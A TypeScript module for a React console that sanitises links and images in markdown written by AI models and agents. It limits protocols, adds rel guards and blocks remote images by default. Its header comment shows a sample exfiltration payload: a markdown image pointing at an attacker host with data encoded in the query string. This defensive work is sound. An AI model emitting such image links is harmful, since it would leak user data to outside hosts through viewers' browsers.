import { createElement, type ComponentProps, type ReactElement } from "react";
import type { Components, ExtraProps } from "react-markdown";

// Model replies and agent-written workspace files are untrusted input. A
// reply that embeds `![x](https://attacker.example/log?d=<data>)` would make
// every viewer's browser fetch that URL with whatever the model encoded in
// the query string, and a bare `[x](https://…)` opens with no `rel` guard.
//
// react-markdown 10's `defaultUrlTransform` already runs before these
// components and empties `href`/`src` for every protocol outside
// `https?`, `ircs?`, `mailto`, and `xmpp`, so `javascript:`, `data:`, and
// `vbscript:` never arrive with a live value. It does not: narrow that list
// to the protocols the console needs, drop the empty anchor it leaves
// behind, add `rel`/`target` to external links, or stop a remote `<img>`
// from fetching. Those are the gaps this module closes. The classifier still
// refuses `javascript:` on its own so the policy holds if the transform is
// ever relaxed.
//
// This file stays `.ts` with `createElement` so `node --test` can load it
// through `--experimental-strip-types`, which cannot strip JSX.

const PERMITTED_LINK_PROTOCOLS: ReadonlySet<string> = new Set(["http:", "https:", "mailto:"]);
const PERMITTED_IMAGE_PROTOCOLS: ReadonlySet<string> = new Set(["http:", "https:"]);

// A reserved-TLD base lets `new URL` resolve relative references; anything
// whose resolved origin differs from it is remote. The scheme guard rejects a
// literal `https://console.invalid/…` written by the model.
const RELATIVE_BASE = "https://console.invalid/";
const RELATIVE_ORIGIN = new URL(RELATIVE_BASE).origin;
const SCHEME_PREFIX = /^[a-z][a-z0-9+.-]*:/i;

export const EXTERNAL_IMAGE_BLOCKED_MARKER = "external image blocked";

type UntrustedUrl =
  | { kind: "relative"; href: string }
  | { kind: "absolute"; href: string; url: URL }
  | { kind: "blocked" };

export function classifyUntrustedUrl(raw: string | undefined): UntrustedUrl {
  const value = raw?.trim() ?? "";
  if (value === "") return { kind: "blocked" };
  let url: URL;
  try {
    url = new URL(value, RELATIVE_BASE);
  } catch {
    return { kind: "blocked" };
  }
  if (url.origin === RELATIVE_ORIGIN && !SCHEME_PREFIX.test(value)) {
    return { kind: "relative", href: value };
  }
  return { kind: "absolute", href: value, url };
}

export type UntrustedMarkdownPolicy = {
  /** Origins (`scheme://host[:port]`) whose images may load. Relative sources always may. */
  imageOrigins: readonly string[];
};

type AnchorProps = ComponentProps<"a"> & ExtraProps;
type ImageProps = ComponentProps<"img"> & ExtraProps;

function UntrustedMarkdownLink({ node: _node, href, children, ...rest }: AnchorProps): ReactElement {
  const target = classifyUntrustedUrl(href);
  if (target.kind === "relative") {
    return createElement("a", { ...rest, href: target.href }, children);
  }
  if (target.kind === "absolute" && PERMITTED_LINK_PROTOCOLS.has(target.url.protocol)) {
    if (target.url.protocol === "mailto:") {
      return createElement("a", { ...rest, href: target.href }, children);
    }
    return createElement(
      "a",
      { ...rest, href: target.href, rel: "noopener noreferrer", target: "_blank" },
      children,
    );
  }
  // Blocked: keep the link text visible, drop the anchor entirely.
  return createElement("span", { title: rest.title }, children);
}

function blockedImage(alt: string | undefined, origin: string | undefined): ReactElement {
  return createElement(
    "span",
    {
      role: "img",
      "aria-label": alt ? `${alt} (${EXTERNAL_IMAGE_BLOCKED_MARKER})` : EXTERNAL_IMAGE_BLOCKED_MARKER,
      title: origin ? `${EXTERNAL_IMAGE_BLOCKED_MARKER}: ${origin}` : EXTERNAL_IMAGE_BLOCKED_MARKER,
      className:
        "inline-flex max-w-full items-baseline gap-1.5 rounded border border-dashed border-current/40 px-1.5 py-0.5 align-baseline font-sans text-[11px]",
    },
    alt ? createElement("span", { className: "truncate" }, alt) : null,
    createElement(
      "span",
      { className: "shrink-0 uppercase tracking-wide opacity-70" },
      EXTERNAL_IMAGE_BLOCKED_MARKER,
    ),
  );
}

export function createUntrustedMarkdownComponents(policy: UntrustedMarkdownPolicy): Components {
  const imageOrigins = new Set(policy.imageOrigins.map((origin) => new URL(origin).origin));

  function UntrustedMarkdownImage({ node: _node, src, alt, ...rest }: ImageProps): ReactElement {
    const source = classifyUntrustedUrl(src);
    if (source.kind === "relative") {
      return createElement("img", { ...rest, src: source.href, alt, referrerPolicy: "no-referrer" });
    }
    if (
      source.kind === "absolute" &&
      PERMITTED_IMAGE_PROTOCOLS.has(source.url.protocol) &&
      imageOrigins.has(source.url.origin)
    ) {
      return createElement("img", { ...rest, src: source.href, alt, referrerPolicy: "no-referrer" });
    }
    return blockedImage(alt, source.kind === "absolute" ? source.url.origin : undefined);
  }

  return { a: UntrustedMarkdownLink, img: UntrustedMarkdownImage };
}

/** Default policy for model replies and agent-written files: no remote images. */
export const UNTRUSTED_MARKDOWN_COMPONENTS: Components = createUntrustedMarkdownComponents({
  imageOrigins: [],
});
